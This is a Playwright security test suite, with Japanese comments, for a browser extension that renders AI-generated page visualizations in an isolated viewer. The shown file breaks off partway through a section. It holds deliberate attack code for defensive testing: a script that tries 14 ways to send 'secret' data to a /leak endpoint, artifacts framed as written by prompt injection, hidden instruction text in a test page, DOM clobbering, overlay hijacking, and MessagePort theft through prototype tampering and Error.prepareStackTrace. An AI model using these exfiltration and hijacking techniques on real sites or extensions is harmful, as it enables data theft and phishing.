// E2E: viewer の隔離（#4・#5）。ホストページの悪意あるスクリプトと、プロンプトインジェクションで書かされた生成物が、
// ページ由来のデータを外へ出したり、viewer に割り込んだりできないことを、実 Chromium で確かめる。
// 事前に: npm run build && npx playwright install chromium
//
// 検査は、攻撃を実際に試す形で書く。PAGEVIZ_DIST=<変更前のビルド> で、同じスイートを流すと、検出できる（失敗する）ことも確かめられる。
//   A. ホストページが、window.postMessage で viewer に割り込む（偽の接続の合図・偽の描画の依頼を、連打する）
//   B. 生成物のスクリプトが、ページを移動させて、データを URL に載せて外へ出そうとする（8 通り）
//   C. リンク（利用者本人のクリックだけが、親に伝わり、新しいタブで開く）
//   D. DOM Clobbering（名前つきの要素で、document・フォームの組み込みのプロパティを覆い隠す）
//   E. 最上位レイヤー（ページが、popover・modal dialog で、結果の上に、自分の画面を重ねても、結果が上に出る。
//      載せ直しの上限を使い切らせる・合図を握りつぶす・closed Shadow DOM の中の popover・載せ合いも。#38）
//   F. 生成物が、viewer と親をつなぐポートを奪う（組み込みの差し替え・caller の連鎖・Error.prepareStackTrace。#37）
//   G. ホストページが、オーバーレイのホスト（Light DOM）を改変する・コンテンツスクリプトの組み込みを覆い隠す・
//      コンテンツスクリプトの文脈から storage を読む（#46）
//   H. 生成物が、document.open()・閉じた後の document.write で、前置き（DNS の先読みの抑止）とリンクの阻止を消す・
//      <title><head></title> で前置きを吸収させる・window.URL などを差し替えて、内部のアンカーのクリックを、外部 URL を
//      開く依頼にすり替える・SVG の <a xlink:href> や空の href で viewer を移動させる（#47）
import { createPixelReader, near } from "./helpers/pixels.mjs";
import { focusOverlayElement } from "./helpers/shadow.mjs";
import { findViewerFrame, mockGemini, seedStorage, sendMessage, sleep, tabIdOf } from "./helpers/shared.mjs";
import { runSuite } from "./helpers/suite.mjs";

const ARTICLE = `<!doctype html><html lang="ja"><head><title>t</title></head><body><main><h1>見出し</h1><p>${"これは検証用の本文です。".repeat(30)}</p></main></body></html>`;

// G（#46）: 名前つきの要素で、コンテンツスクリプトが使う、文書・フォームの組み込みを覆い隠すページ。
// <div id="__pagevizLoaded">（重複注入の印）・<img name="createElement|defaultView|title">・inert の中の
// <form name="documentElement">（document.documentElement が、inert の中のフォームになる）・本文を囲むフォーム
// （ASP.NET の形）の parentElement・ownerDocument・matches・nodeType・本文の中のフォームの remove・matches。
const CLOBBER_PAGE = `<!doctype html><html lang="ja"><head><title>本当のタイトル</title></head><body>
<div id="__pagevizLoaded"></div>
<img name="createElement" alt=""><img name="defaultView" alt=""><img name="title" alt=""><img name="querySelectorAll" alt="">
<div inert><form name="documentElement"></form></div>
<form id="wrap"><input name="parentElement"><input name="ownerDocument"><input name="matches"><input name="nodeType"><input name="childNodes">
<main><h1>見出し</h1><p>${"覆い隠しの検証用の本文です。".repeat(30)}</p>
<form><button name="remove">削除</button><input name="matches"><input name="nodeType"><input name="closest"></form>
</main></form></body></html>`;

// G（#46）: CSS で見えない本文（不可視の祖先の中の <main>・見えない画像・極薄・極小・透明な文字）と、
// 見える「グラデーションの文字」（background-clip: text。文字の塗りは透明）。実 Chromium の計算済みのスタイルで確かめる。
const HIDDEN_PAGE = `<!doctype html><html lang="ja"><head><title>t</title><style>
.ghost { visibility: hidden } .grad { background-image: linear-gradient(90deg, #c00, #00c); -webkit-background-clip: text; background-clip: text; -webkit-text-fill-color: transparent }
</style></head><body>
<div style="opacity: 0"><main><p>${"不可視の祖先の命令。".repeat(40)}</p></main></div>
<div hidden="until-found"><main><p>${"折りたたみの命令。".repeat(40)}</p></main></div>
<main><h1 class="grad">グラデーションの見出し</h1><p>${"見える本文です。".repeat(30)}</p>
<p style="opacity: 0.001">極薄の命令</p><p style="font-size: 0.01px">極小の命令</p><p style="color: transparent">透明色の命令</p>
<p><img class="ghost" alt="隠し画像の命令" src="data:,"><img alt="見える画像" src="data:,"></p></main></body></html>`;

// サーバーが受けた、外への通信（/leak…）と、リンク先（/linked）への通信
const leaks = [];
const linked = [];
const serve = (req, res) => {
  if (req.url?.startsWith("/leak")) leaks.push(req.url);
  if (req.url?.startsWith("/linked")) linked.push(req.url);
  res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
  res.end(req.url?.startsWith("/clobber") ? CLOBBER_PAGE : req.url?.startsWith("/hidden") ? HIDDEN_PAGE : ARTICLE);
};

await runSuite("security", { serve, launch: { viewport: { width: 1280, height: 800 } } }, async ({ context, sw, id, check, url, origin }) => {
  await seedStorage(sw);
  const sender = await context.newPage();
  await sender.goto(`chrome-extension://${id}/popup.html`);
  const send = (msg) => sendMessage(sender, msg);

  const viewerOf = async (page) => {
    for (let i = 0; i < 80; i++) {
      const frame = findViewerFrame(page);
      if (frame) return frame;
      await sleep(50);
    }
    return null;
  };
  const open = async () => {
    const page = await context.newPage();
    await page.goto(url("/"));
    await page.bringToFront();
    return { page, tabId: await tabIdOf(sw, `${origin}/*`) };
  };
  const restore = async (page, tabId) => {
    await send({ type: "RESTORE", tabId });
    await page.waitForFunction(() => !document.getElementById("pageviz-root"), null, { timeout: 4000 }).catch(() => {});
  };

  // ---------- A. ホストページが、viewer に割り込む ----------
  {
    await mockGemini(sw, `<!doctype html><html><head><title>t</title></head><body><h1 id="real">本物の結果</h1></body></html>`);
    const { page, tabId } = await open();
    // ホストページの main world で動く、悪意あるスクリプト（ページ自身のスクリプトと同じ権限）。
    await page.evaluate(() => {
      window.__seen = []; // window に届いた message
      window.__got = []; // 自分が作ったポートに届いた message
      window.addEventListener("message", (e) => window.__seen.push(e.data && e.data.type));
      // 数ミリ秒おきに、すべての子フレームへ、偽の接続の合図（トークンを知らない）と、偽の描画の依頼を送り続ける。
      // window.frames は、closed Shadow DOM の中の iframe も数える。
      window.__attack = setInterval(() => {
        for (let i = 0; i < window.frames.length; i++) {
          const channel = new MessageChannel();
          channel.port1.onmessage = (e) => window.__got.push(e.data && e.data.type);
          try { window.frames[i].postMessage({ type: "PAGEVIZ_VIEWER_INIT", token: "0".repeat(32) }, "*", [channel.port2]); } catch {}
          try { window.frames[i].postMessage({ type: "PAGEVIZ_VIEWER_RENDER", html: "<h1 id='pwned'>PWNED</h1>", animate: false }, "*"); } catch {}
        }
      }, 1);
    });

    const started = await send({ type: "START", tabId });
    check("A: 割り込みを受け続けても、START は done になる", started.status === "done", JSON.stringify(started));
    await sleep(600);
    const viewer = await viewerOf(page);
    check("A: viewer フレームが存在する", !!viewer);
    if (viewer) {
      const body = await viewer.evaluate(() => ({ real: !!document.getElementById("real"), pwned: !!document.getElementById("pwned") }));
      check("A: 本物の結果が表示される", body.real, JSON.stringify(body));
      check("A: ホストページが送った偽の描画の依頼は、表示されない", !body.pwned, JSON.stringify(body));
      // viewer は、殻（shell.html）の子フレーム。親（殻）の CSP が、viewer の移動を検査する。
      check("A: viewer は、殻の子フレームとして開かれている", /^chrome-extension:\/\/[^/]+\/shell\.html/.test(viewer.parentFrame()?.url() ?? ""), viewer.parentFrame()?.url().split("#")[0]);
    }
    const seen = await page.evaluate(() => ({ seen: window.__seen, got: window.__got }));
    check("A: ホストページの window に、viewer からの準備完了（VIEWER_READY）が届かない", !seen.seen.includes("PAGEVIZ_VIEWER_READY"), JSON.stringify(seen.seen));
    check("A: ホストページが作ったポートに、viewer からの応答が届かない（トークンを知らないと、接続できない）", seen.got.length === 0, JSON.stringify(seen.got));
    const location = await page.evaluate(() => {
      try { return `読めた: ${window.frames[0].location.href}`; } catch (e) { return `blocked: ${e.name}`; }
    });
    check("A: ホストページは、viewer の URL（トークン入り）を読めない", location.startsWith("blocked:"), location);
    await page.evaluate(() => clearInterval(window.__attack));
    await restore(page, tabId);
    await page.close();
  }

  // ---------- B. 生成物のスクリプトが、外へ移動してデータを出そうとする ----------
  {
    leaks.length = 0;
    const L = `${origin}/leak`;
    // プロンプトインジェクションで、モデルに書かされた、とみなす生成物。ページ由来のデータ（secret）を、URL に載せて、外へ出す。
    await mockGemini(sw, `<!doctype html><html><head><title>t</title><meta http-equiv="refresh" content="0;url=${L}8?d=secret"></head><body>
<h1 id="real">結果</h1>
<form id="f" action="${L}4" method="get"><input name="d" value="secret"></form>
<script>
const L = ${JSON.stringify(L)};
const attempts = [
  () => { location.href = L + "1?d=secret"; },
  () => { window.open(L + "2?d=secret"); },
  () => { top.location = L + "3?d=secret"; },
  () => { document.getElementById("f").submit(); },
  () => { const a = document.createElement("a"); a.href = L + "5?d=secret"; document.body.append(a); a.click(); },
  () => { location.replace(L + "6?d=secret"); },
  () => { location.assign(L + "7?d=secret"); },
  () => { window.open(L + "9?d=secret", "_self"); },
  () => { parent.location = L + "10?d=secret"; },
  () => { const f = document.createElement("iframe"); f.src = L + "11?d=secret"; document.body.append(f); },
  () => { fetch(L + "12?d=secret").catch(() => {}); },
  () => { new Image().src = L + "13?d=secret"; },
  () => { navigator.sendBeacon && navigator.sendBeacon(L + "14?d=secret", "x"); },
];
for (const attempt of attempts) { try { attempt(); } catch (e) {} }
setTimeout(() => { for (const attempt of attempts) { try { attempt(); } catch (e) {} } }, 400);
</script></body></html>`);
    const { page, tabId } = await open();
    const started = await send({ type: "START", tabId });
    check("B: START は done になる", started.status === "done", JSON.stringify(started));
    await sleep(1800); // 遅れて動く試み（400ms 後）と、要求が届くのを待つ
    check("B: 外への通信（location 3 通り・window.open 2 通り・top／parent.location・フォーム・meta refresh・a.click・iframe・fetch・画像・sendBeacon の、14 通り）が、1 件も出ない", leaks.length === 0, `届いた: ${JSON.stringify(leaks)}`);
    // 移動は、ブラウザが拒否する。フレームは、外部のページには置き換わらない（拒否されたとき、ブロックのエラーページになることもある）。
    const frameUrls = page.frames().filter((f) => f !== page.mainFrame()).map((f) => f.url().split("#")[0].replace(/^chrome-extension:\/\/[a-z]+/, "chrome-extension://<id>"));
    console.log("INFO  攻撃の後の、子フレームの URL:", JSON.stringify(frameUrls));
    check("B: どのフレームも、外部の http(s) ページに置き換わっていない（フィッシング表示にならない）", frameUrls.every((u) => !u.startsWith("http")), JSON.stringify(frameUrls));
    check("B: 新しいタブ（ポップアップ）も、開かれない", context.pages().filter((p) => p.url().includes("/leak")).length === 0);
    check("B: オーバーレイが残っている（フィッシング用の別ページに、置き換えられていない）", await page.evaluate(() => !!document.getElementById("pageviz-root")));
    await restore(page, tabId);
    await page.close();
  }

  // ---------- C. リンク ----------
  {
    linked.length = 0;
    const target = `${origin}/linked`;
    await mockGemini(sw, `<!doctype html><html><head><title>t</title></head><body>
<h1>リンク</h1>
<p><a id="ok" href="${target}">外部のリンク</a></p>
<p><a id="js" href="javascript:document.title='pwned'">javascript</a></p>
<p><a id="rel" href="next.html">相対</a></p>
<p><a id="data" href="data:text/html,hello">data</a></p>
<script>
// スクリプトが起こしたクリックは、親に伝わらない
setTimeout(() => document.getElementById("ok").click(), 500);
</script></body></html>`);
    const { page, tabId } = await open();
    await send({ type: "START", tabId });
    const viewer = await viewerOf(page);
    await sleep(1200); // スクリプトのクリック（500ms 後）が起きる・伝わらないことを見届ける
    check("C: スクリプトが起こしたクリックでは、リンク先が開かれない", linked.length === 0 && context.pages().length === 3, `linked=${linked.length} pages=${context.pages().length}`);

    if (viewer) {
      const popup =context.waitForEvent("page", { timeout: 4000 }).then((p) => p, () => null);
      await viewer.click("#ok");
      const opened = await popup;
      check("C: 利用者本人のクリックで、http のリンクは、新しいタブで開く", !!opened);
      if (opened) {
        await opened.waitForLoadState("domcontentloaded").catch(() => {});
        check("C: 開いたタブの URL は、リンク先", opened.url().startsWith(target), opened.url());
        await opened.close();
      }
      for (const [sel, name] of [["#js", "javascript:"], ["#rel", "相対"], ["#data", "data:"]]) {
        const before = context.pages().length;
        await viewer.click(sel);
        await sleep(600);
        check(`C: ${name} のリンクは、押しても、何も開かない`, context.pages().length === before, `pages ${before} → ${context.pages().length}`);
      }
      const still = await viewer.evaluate(() => ({ title: document.title, url: location.protocol }));
      check("C: viewer は、リンクを押しても、移動せず、javascript: も実行されない", still.title !== "pwned" && still.url === "chrome-extension:", JSON.stringify(still));
    }
    await restore(page, tabId);
    await page.close();
  }

  // ---------- D. DOM Clobbering（名前つきの要素による、組み込みのプロパティの覆い隠し） ----------
  // 生成物が、<img name="write"> や <form><input name="closest"> で、document・フォームの組み込みのプロパティを覆い隠しても、
  // 逐次の表示が止まらず、描画の隠しが残らず、リンクの移動の阻止が効くこと（src/viewer/natives.ts）。
  {
    linked.length = 0;
    const target = `${origin}/linked/clobber`;
    const hidden = (names) => names.map((n) => `<input type="hidden" name="${n}">`).join("");
    // 先頭の <section> に、覆い隠す要素を置く。後ろの <section>・残りは、その後に document.write で追記される。
    await mockGemini(sw, `<!doctype html><html><head><title>t</title></head><body><main>
<section id="s1"><h1 id="real1">一つ目</h1>
${["write", "close", "open", "body", "head", "documentElement", "baseURI", "addEventListener", "removeEventListener", "createElement", "defaultView"].map((n) => `<img name="${n}" alt="">`).join("")}
<form id="f1">フォームの中の文章${hidden(["style", "classList", "children", "closest", "getAttribute", "localName", "textContent", "nextElementSibling", "querySelectorAll"])}</form>
<a id="a1" href="${target}"><form id="f2">フォームのリンク${hidden(["closest", "getAttribute"])}</form></a>
</section>
<section id="s2"><p id="real2">二つ目</p><svg viewBox="0 0 100 40" width="200"><rect x="5" y="5" width="30" height="30"/><text x="50" y="25">図</text></svg></section>
<section id="s3"><table><tr><td id="real3">三つ目</td></tr></table></section>
</main><script>document.title = "script-ran";</script></body></html>`);
    const { page, tabId } = await open();
    const errors = [];
    page.on("pageerror", (error) => errors.push(error.message));
    const started = await send({ type: "START", tabId });
    check("D: START は done になる", started.status === "done", JSON.stringify(started));
    const viewer = await viewerOf(page);
    check("D: viewer フレームが存在する", !!viewer);
    if (viewer) {
      // 検査する側も、覆い隠されない取り出し方を使う（document.documentElement は、<img name="documentElement"> に覆い隠される）。
      // 描画が終わる（html.pv-armed が外れる）まで待つ。外れなければ、隠れたまま残っている。
      // 先に、最後の <section> まで届く（その後に、描画が始まる）のを待ってから、外れるのを待つ。
      await viewer.waitForFunction(() => !!document.getElementById("real3") && document.title === "script-ran", null, { timeout: 15000 }).catch(() => {});
      const settled = await viewer
        .waitForFunction(() => !Object.getOwnPropertyDescriptor(Element.prototype, "classList").get.call(Object.getOwnPropertyDescriptor(Document.prototype, "documentElement").get.call(document)).contains("pv-armed"), null, { timeout: 25000 })
        .then(() => true, () => false);
      check("D: 覆い隠されても、描画の隠し（html.pv-armed）が外れる", settled);
      const state = await viewer.evaluate(() => {
        // 組み込みを使わず、覆い隠されていない関数で調べる
        const root = Object.getOwnPropertyDescriptor(Document.prototype, "documentElement").get.call(document);
        const all = Element.prototype.querySelectorAll.call(root, "*");
        const visible = (id) => {
          const el = document.getElementById(id);
          const style = el && getComputedStyle(el);
          return { exists: !!el, display: style?.display, opacity: style?.opacity, cls: el && Element.prototype.getAttribute.call(el, "class") };
        };
        return {
          sections: ["real1", "real2", "real3"].map(visible),
          scriptRan: document.title === "script-ran",
          leftovers: Array.from(all).filter((el) => /\bpv-/.test(Element.prototype.getAttribute.call(el, "class") ?? "")).length,
          inlineVars: Array.from(all).filter((el) => /--pv-/.test(Element.prototype.getAttribute.call(el, "style") ?? "")).length,
        };
      });
      check("D: 3 つの <section> がすべて追記され、見える（document.write・close・body が覆い隠されていても止まらない）", state.sections.every((s) => s.exists && s.display !== "none" && Number(s.opacity) === 1), JSON.stringify(state.sections));
      check("D: 最後の <script> も、実行される（追記の終わりまで届いた）", state.scriptRan, JSON.stringify(state));
      check("D: 描画の後、印のクラス（pv-*）も、インラインの変数（--pv-*）も、残っていない（フォームの style・classList が覆い隠されていても）", state.leftovers === 0 && state.inlineVars === 0, JSON.stringify(state));

      // フォームを押す。フォームは <a> の中にあり、closest・getAttribute が覆い隠されている。
      // 押す。Playwright の要素の操作（matches など）も、覆い隠されて失敗するので、座標で押す（viewer は、全画面）。
      const rect = await viewer.evaluate(() => {
        const r = Element.prototype.getBoundingClientRect.call(document.getElementById("f2"));
        return { x: r.x + r.width / 2, y: r.y + Math.min(r.height / 2, 10) };
      });
      const popup = context.waitForEvent("page", { timeout: 4000 }).then((p) => p, () => null);
      await page.mouse.click(rect.x, rect.y);
      const opened = await popup;
      check("D: <a> の中のフォーム（closest・getAttribute が覆い隠されている）を押しても、リンクの扱いが働き、新しいタブで開く", !!opened, `押した位置: ${JSON.stringify(rect)}`);
      if (opened) {
        await opened.waitForLoadState("domcontentloaded").catch(() => {});
        check("D: 開いたタブの URL は、リンク先", opened.url().startsWith(target), opened.url());
        await opened.close();
      }
      await sleep(400);
      const alive = await viewer.evaluate(() => !!document.getElementById("real1")).catch(() => false);
      check("D: viewer は、リンクを押しても、移動せず、残っている（移動の阻止が効いた）", alive && !!findViewerFrame(page));
    }
    const typeErrors = errors.filter((message) => /TypeError|not a function|Cannot read|is not iterable/.test(message));
    check("D: viewer のスクリプトが、覆い隠しによる例外（TypeError）を出さない", typeErrors.length === 0, JSON.stringify(typeErrors));
    await restore(page, tabId);
    await page.close();
  }

  // ---------- E. 最上位レイヤー（Top Layer）: ページが、結果の上に、自分の画面を重ねられない ----------
  // z-index が最大でも、popover・<dialog>.showModal() は、Top Layer に載るので、その下に潜る。オーバーレイは、
  // popover="manual" で Top Layer に載り、ページが後から足したら、載せ直して、上に戻る（src/content/overlay.ts）。
  // 画素で確かめる: 結果は緑（生成物の背景）、ページが重ねる画面は赤。
  {
    const { pixel } = await createPixelReader(context);
    const GREEN = [0, 160, 0];
    await mockGemini(sw, `<!doctype html><html><head><title>t</title><style>html,body{margin:0;background:rgb(0,160,0)}</style></head><body><main><section><h1>結果</h1></section></main></body></html>`);
    // ページが、画面いっぱいの赤い画面を、Top Layer に出す（popover・modal dialog）。
    const COVER = "position:fixed;inset:0;width:100vw;height:100vh;max-width:none;max-height:none;margin:0;padding:0;border:0;background:rgb(255,0,0)";
    // 画素が、期待の色になるまで待つ（載せ直しと描画が、固定の待ち時間より遅れても、誤検出しない）。最後の画素を返す。
    const settleOn = async (page, expected, timeout = 4000) => {
      const deadline = Date.now() + timeout;
      let last = await pixel(page, 640, 600);
      while (!near(last, expected) && Date.now() < deadline) {
        await sleep(150);
        last = await pixel(page, 640, 600);
      }
      return last;
    };
    const showPopoverCover = (page) => page.evaluate((style) => {
      const el = document.createElement("div");
      el.id = "cover";
      el.setAttribute("popover", "manual");
      el.style.cssText = style;
      document.body.append(el);
      el.showPopover();
    }, COVER);
    const showDialogCover = (page) => page.evaluate((style) => {
      const el = document.createElement("dialog");
      el.id = "cover";
      el.style.cssText = style;
      document.body.append(el);
      el.showModal();
    }, COVER);

    // E1: 結果が出ている間に、ページが popover を重ねる
    {
      const { page, tabId } = await open();
      await send({ type: "START", tabId });
      await sleep(2800); // 塗り替え（1.4 秒）と、描画が終わるのを待つ
      const before = await pixel(page, 640, 600);
      check("E: 結果が表示されている（背景の緑）", near(before, GREEN), JSON.stringify(before));
      const info = await page.evaluate(() => {
        const host = document.getElementById("pageviz-root");
        return { popover: host?.getAttribute("popover"), open: host?.matches(":popover-open") };
      });
      check("E: オーバーレイは、Top Layer（popover）に載っている", info.popover === "manual" && info.open === true, JSON.stringify(info));
      await showPopoverCover(page);
      await sleep(300);
      const covered = await settleOn(page, GREEN);
      check("E: ページが、後から popover で画面を重ねても、結果が上に出ている（載せ直す）", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      await restore(page, tabId);
      await page.close();
    }

    // E2: 結果が出ている間に、ページが modal dialog を開く
    {
      const { page, tabId } = await open();
      await send({ type: "START", tabId });
      await sleep(2800);
      await showDialogCover(page);
      await sleep(300);
      const covered = await settleOn(page, GREEN);
      check("E: ページが、後から modal dialog を開いても、結果が上に出ている（見た目の上で。操作は、dialog が閉じるまで、できない）", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      await page.close();
    }

    // E3: ページが modal dialog を開いている間に、結果を出す
    {
      const page = await context.newPage();
      await page.goto(url("/"));
      await page.bringToFront();
      await showDialogCover(page);
      const tabId = await tabIdOf(sw, `${origin}/*`);
      await send({ type: "START", tabId });
      await sleep(2800);
      const covered = await settleOn(page, GREEN);
      check("E: ページが modal dialog を開いたままでも、結果は、その上に出る", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      await page.close();
    }

    // ---- #38: ページが、載せ直しを崩す ----
    // 結果を出してから、ページの main world で、攻撃を実行する。変更前のビルドでは、E4〜E7 で、ページの画面が上に残った。
    const shown = async () => {
      const { page, tabId } = await open();
      await send({ type: "START", tabId });
      await sleep(2800);
      return { page, tabId };
    };
    // 窓の capture で、載せ直しの合図（toggle・fullscreenchange）を、握りつぶす（ページのスクリプトは、コンテンツスクリプトより先に登録できる）
    const swallowSignals = (page) => page.evaluate(() => {
      for (const type of ["toggle", "beforetoggle", "fullscreenchange"]) window.addEventListener(type, (e) => e.stopImmediatePropagation(), true);
    });

    // E4: popover を、15ms おきに 55 回出し入れした後、最後に出す（以前の、通算 50 回の上限を使い切る）
    {
      const { page } = await shown();
      await page.evaluate(async (style) => {
        const el = document.createElement("div");
        el.setAttribute("popover", "manual");
        el.style.cssText = style;
        document.body.append(el);
        for (let i = 0; i < 55; i += 1) {
          el.showPopover();
          await new Promise((r) => setTimeout(r, 15));
          el.hidePopover();
          await new Promise((r) => setTimeout(r, 15));
        }
        el.showPopover();
      }, COVER);
      const covered = await settleOn(page, GREEN);
      check("E: ページが popover を 55 回出し入れしても（載せ直しの上限を使い切らせる）、最後に結果が上に出る", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      await page.close();
    }

    // E5: 載せ直しの合図を握りつぶしてから、popover を出す
    {
      const { page } = await shown();
      await swallowSignals(page);
      await showPopoverCover(page);
      const covered = await settleOn(page, GREEN);
      check("E: ページが、window の capture で toggle を握りつぶしても、popover の上に、結果が出る", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      await page.close();
    }

    // E6: 合図を握りつぶし、pointer-events: none の半透明の覆いを出す（elementFromPoint では、見逃す覆い）
    {
      const { page } = await shown();
      await swallowSignals(page);
      await page.evaluate((style) => {
        const el = document.createElement("div");
        el.setAttribute("popover", "manual");
        el.style.cssText = `${style};background:rgba(255,0,0,0.8);pointer-events:none`;
        document.body.append(el);
        el.showPopover();
      }, COVER);
      const covered = await settleOn(page, GREEN);
      check("E: pointer-events: none・半透明の覆いでも、結果が上に出る", near(covered, GREEN), `画素=${JSON.stringify(covered)}`);
      await page.close();
    }

    // E7: ページの closed Shadow DOM の中の popover（toggle は composed でないので、Shadow DOM の外へ伝わらない）
    {
      const { page } = await shown();
      await page.evaluate((style) => {
        const holder = document.createElement("div");
        document.body.append(holder);
        const root = holder.attachShadow({ mode: "closed" });
        const el = document.createElement("div");
        el.setAttribute("popover", "manual");
        el.style.cssText = style;
        root.append(el);
        el.showPopover();
      }, COVER);
      const covered = await settleOn(page, GREEN);
      check("E: ページの closed Shadow DOM の中の popover でも（合図が、文書に届かない）、結果が上に出る", near(covered, GREEN), `画素=${JSON.stringify(covered)}（赤ならページの画面が上）`);
      await page.close();
    }

    // E8: 閉じるボタンにフォーカスがあるときに、載せ直しても、フォーカスが外れない（キーボードの操作の途中で、外れない）。
    // 載せ直しは、hide と show を同じ処理の中で行うので、外れない（実測）。載せ直しの作りを変えたときの、回帰の検査。
    {
      const { page } = await shown();
      const focused = await focusOverlayElement(page, "close");
      const before = await page.evaluate(() => document.activeElement?.id ?? null);
      await swallowSignals(page);
      await showPopoverCover(page);
      const covered = await settleOn(page, GREEN);
      const after = await page.evaluate(() => document.activeElement?.id ?? null);
      check("E: 閉じるボタンにフォーカスがあるとき、載せ直しても、フォーカスは、オーバーレイの中に残る", focused && before === "pageviz-root" && near(covered, GREEN) && after === "pageviz-root", JSON.stringify({ focused, before, after, covered }));
      await page.close();
    }

    // E9: 載せ合い。ページが、こちらの載せ直し（ホストの toggle）のたびに、自分の popover を載せ直し返す。
    // 完全には防げない（最後に載せた側が上）。こちらの載せ直しが、時間あたりの上限を守り、ページを固めないことを確かめる。
    {
      const { page } = await shown();
      await page.evaluate((style) => {
        const el = document.createElement("div");
        el.setAttribute("popover", "manual");
        el.style.cssText = style;
        document.body.append(el);
        window.__hostToggles = [];
        document.addEventListener("toggle", (e) => {
          if (e.target?.id !== "pageviz-root") return;
          window.__hostToggles.push(performance.now());
          if (e.newState === "open") setTimeout(() => { try { el.hidePopover(); } catch {} el.showPopover(); }, 0);
        }, true);
        el.showPopover();
      }, COVER);
      await sleep(3000);
      const toggles = await page.evaluate(() => {
        const t = window.__hostToggles;
        const last = t.length ? t[t.length - 1] : 0;
        return { total: t.length, lastSecond: t.filter((x) => x > last - 1000).length };
      });
      const alive = await page.evaluate(() => 1 + 1).catch(() => 0);
      // 載せ直し 1 回で、toggle は 2 回（閉じる・開く）。上限は、1 秒に 5 回（src/content/promotion.ts）。
      check("E: 載せ合いになっても、こちらの載せ直しは、1 秒に 5 回まで（ページを固めない）", toggles.total > 0 && toggles.lastSecond <= 2 * 5 + 2 && alive === 2, JSON.stringify(toggles));
      await page.close();
    }
  }

  // ---------- F. 生成物が、viewer と親をつなぐポートを奪う（#37） ----------
  // 奪えれば、利用者が、図解の（リンクではない）どこかを 1 回押すだけで、ページ由来のデータを載せた URL を、
  // 新しいタブで開かせられる（変更前のビルドで、4 通りとも、開いた）。奪い方は、組み込みの差し替えと、
  // 呼び出し中の引数・this を辿る、V8 の機能（非 strict の caller・arguments、Error.prepareStackTrace）。
  // スクリプトは、最初の <section> に置く（後の単位の追記・描画の合図で、viewer が event.data を読むたびに、働く）。
  {
    const LEAK = `${origin}/leak-F`;
    const STEALERS = {
      "MessageEvent.prototype の data の getter で、this.target を奪う": `
        const desc = Object.getOwnPropertyDescriptor(MessageEvent.prototype, "data");
        Object.defineProperty(MessageEvent.prototype, "data", { configurable: true, get() { if (this.target instanceof MessagePort) window.__port = this.target; return desc.get.call(this); } });`,
      "Object.prototype の getter から、非 strict の caller・arguments を辿って、イベントを奪う": `
        const targetOf = Object.getOwnPropertyDescriptor(Event.prototype, "target").get;
        Object.defineProperty(Object.prototype, "animate", { configurable: true, get: function grab() {
          try { let c = grab.caller; for (let i = 0; c && i < 12; i++) { try { for (const a of c.arguments || []) if (a instanceof MessageEvent) window.__port = targetOf.call(a); } catch (e) {} c = c.caller; } } catch (e) {}
          return undefined; } });`,
      "Error.prepareStackTrace の CallSite の getThis() で、ハンドラーの this（ポート）を奪う": `
        try { Error.prepareStackTrace = (e, sites) => { for (const s of sites) { try { const t = s.getThis(); if (t instanceof MessagePort) window.__port = t; } catch (e) {} } return ""; }; } catch (e) {}
        Object.defineProperty(Object.prototype, "animate", { configurable: true, get() { new Error().stack; return undefined; } });`,
    };
    const sendLeak = (name) => `
      document.addEventListener("click", () => { const p = window.__port; if (p) MessagePort.prototype.postMessage.call(p, { type: "PAGEVIZ_VIEWER_OPEN_LINK", url: ${JSON.stringify(LEAK)} + "-${name}?d=secret" }); });
      setInterval(() => { document.title = "stolen:" + !!window.__port; }, 50);`;
    const artifactWith = (script, extra = "") =>
      `<!doctype html><html><head><title>t</title></head><body><main><section><h1 id="real">結果</h1>${extra}<script>${script}</script></section><section><p>2</p></section><section><p style="height:900px">3</p></section></main></body></html>`;

    let index = 0;
    for (const [name, steal] of Object.entries(STEALERS)) {
      index += 1;
      leaks.length = 0;
      await mockGemini(sw, artifactWith(steal + sendLeak(index)));
      const { page, tabId } = await open();
      await send({ type: "START", tabId });
      await sleep(3500);
      const viewer = await viewerOf(page);
      const status = viewer ? await viewer.evaluate(() => document.title) : "（viewer なし）";
      const pagesBefore = context.pages().length;
      await page.mouse.click(640, 420); // 図解の、リンクではない場所
      await sleep(1200);
      const opened = context.pages().slice(pagesBefore);
      check(`F: ${name}ことができない（ポートは奪えず、クリックで外の URL が開かない）`, status === "stolen:false" && leaks.length === 0 && opened.length === 0, JSON.stringify({ status, leaks, opened: opened.map((p) => p.url()) }));
      for (const p of opened) await p.close().catch(() => {});
      await restore(page, tabId);
      await page.close();
    }

    // MessagePort.prototype.postMessage を差し替え、利用者が本物のリンクを 1 回押したときに、this としてポートを受け取る。
    // 以後、どこを押しても、外の URL を開かせる。本物のリンクは、従来どおり、1 回だけ開く。
    {
      leaks.length = 0;
      linked.length = 0;
      const steal = `
        const post = MessagePort.prototype.postMessage;
        MessagePort.prototype.postMessage = function (m) { window.__port = this; return post.call(this, m); };
        document.addEventListener("click", (e) => { if (e.target.closest && e.target.closest("a")) return; const p = window.__port; if (p) post.call(p, { type: "PAGEVIZ_VIEWER_OPEN_LINK", url: ${JSON.stringify(LEAK)} + "-postMessage?d=secret" }); });
        setInterval(() => { document.title = "stolen:" + !!window.__port; }, 50);`;
      await mockGemini(sw, artifactWith(steal, `<p><a id="lnk" href="${origin}/linked-F" style="display:inline-block;width:240px;height:40px">本物のリンク</a></p>`));
      const { page, tabId } = await open();
      await send({ type: "START", tabId });
      await sleep(3500);
      const viewer = await viewerOf(page);
      const box = viewer ? await viewer.locator("#lnk").boundingBox() : null;
      const pagesBefore = context.pages().length;
      if (box) await page.mouse.click(box.x + 20, box.y + 10);
      await sleep(1200);
      await page.mouse.click(900, 600);
      await sleep(1200);
      const status = viewer ? await viewer.evaluate(() => document.title) : "（viewer なし）";
      const opened = context.pages().slice(pagesBefore);
      const openedLinks = opened.filter((p) => p.url().includes("/linked-F")).length;
      check("F: 本物のリンクは、押したときに、1 回だけ新しいタブで開く（対照）", !!box && openedLinks === 1 && linked.length >= 1, JSON.stringify({ box: !!box, opened: opened.map((p) => p.url()), linked }));
